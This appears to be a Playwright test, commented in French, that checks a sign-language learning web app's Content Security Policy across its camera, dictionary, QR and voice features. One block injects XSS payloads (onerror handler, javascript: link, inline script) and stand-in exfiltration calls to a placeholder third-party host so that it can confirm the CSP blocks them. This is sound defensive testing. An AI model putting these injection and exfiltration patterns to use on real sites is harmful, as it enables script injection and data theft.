// Politique de sécurité du contenu (CSP) : l'app entière tourne sans aucune violation (caméra et moteur,
// dictionnaire vidéo, QR code, phrases, voix), et un texte piégé injecté ne peut ni exécuter de script
// ni envoyer de données à un serveur tiers.
const { chromium } = require('playwright');
const BASE = process.env.BASE || 'http://localhost:8765/';
(async () => {
  const b = await chromium.launch({ args: ['--use-fake-ui-for-media-stream', '--use-fake-device-for-media-stream'] });
  const c = await b.newContext({ permissions: ['camera'], viewport: { width: 390, height: 844 }, serviceWorkers: 'block' });
  await c.addInitScript(() => { window.__csp = []; document.addEventListener('securitypolicyviolation', e => __csp.push(e.violatedDirective + ' ' + e.blockedURI)); });
  const p = await c.newPage(); const errs = []; p.on('pageerror', e => errs.push(e.message));
  const tiers = []; p.on('request', r => { if (!r.url().startsWith(BASE) && !r.url().startsWith('data:') && !r.url().startsWith('blob:')) tiers.push(r.url()); });
  await p.goto(BASE + 'index.html'); await p.waitForFunction(() => window.__sv, null, { timeout: 60000 });
  const etapes = {};
  const csp = async nom => { etapes[nom] = await p.evaluate(() => __csp.splice(0)); };
  await csp('chargement');
  await p.click('#showQR'); await p.waitForTimeout(500); await p.click('#qrClose'); await csp('QR code');
  await p.click('#start');
  await p.waitForFunction(() => { const v = document.getElementById('cam'); return v.readyState >= 2 && !document.getElementById('status')?.textContent.includes('Chargement'); }, null, { timeout: 90000 }).catch(() => {});
  await p.waitForTimeout(4000); await csp('caméra et moteur');
  await p.evaluate(() => document.getElementById('btnLearn').click());
  await p.click('#dictBox summary'); await p.fill('#dictSearch', 'aime');
  await p.waitForFunction(() => document.querySelector('#dictList button'), null, { timeout: 5000 }); await p.click('#dictList button >> nth=0');
  await p.waitForFunction(() => { const v = document.getElementById('popVid'); return v.readyState >= 2 && v.videoWidth > 0; }, null, { timeout: 15000 }).catch(() => {});
  const video = await p.evaluate(() => document.getElementById('popVid').videoWidth > 0);
  await p.click('#popClose'); await csp('vidéo du dictionnaire');
  await p.evaluate(() => __sv.speak('Bonjour')); await p.waitForTimeout(300); await csp('voix');
  // Texte piégé (par ex. un fichier de sauvegarde fabriqué, ou un échappement oublié un jour)
  await p.evaluate(() => {
    const d = document.createElement('div');
    d.innerHTML = '<img src="x" onerror="window.__pwn=1"><a href="javascript:window.__pwn=2" id="pwnA">a</a>';
    document.body.appendChild(d); document.getElementById('pwnA').click();
    const s = document.createElement('script'); s.textContent = 'window.__pwn=3'; document.body.appendChild(s);
    fetch('https://exemple-tiers.invalid/vol?d=' + encodeURIComponent('signes')).catch(() => {});
    new Image().src = 'https://exemple-tiers.invalid/pixel.gif';
  });
  await p.waitForTimeout(800);
  const piege = await p.evaluate(() => ({ pwn: window.__pwn || 0, bloque: __csp.splice(0) }));
  const propre = Object.values(etapes).every(v => !v.length);
  for (const [k, v] of Object.entries(etapes)) console.log(`${k} : ${v.length ? 'VIOLATIONS ' + v.join(' | ') : 'aucune violation ✓'}`);
  console.log(`vidéo lue : ${video ? 'oui' : 'NON'}`);
  console.log(`texte piégé : script exécuté ${piege.pwn ? 'OUI ✗' : 'non ✓'} ; bloqués : ${piege.bloque.length} (${piege.bloque.join(' | ')})`);
  console.log({ errs, tiers: tiers.filter(u => !u.includes('exemple-tiers')) });
  const ok = propre && video && !piege.pwn && piege.bloque.some(x => /connect-src/.test(x)) && piege.bloque.some(x => /img-src/.test(x)) && !errs.length;
  console.log(ok ? 'politique de sécurité (CSP) : OK' : 'politique de sécurité (CSP) : ÉCHEC');
  await b.close();
})();
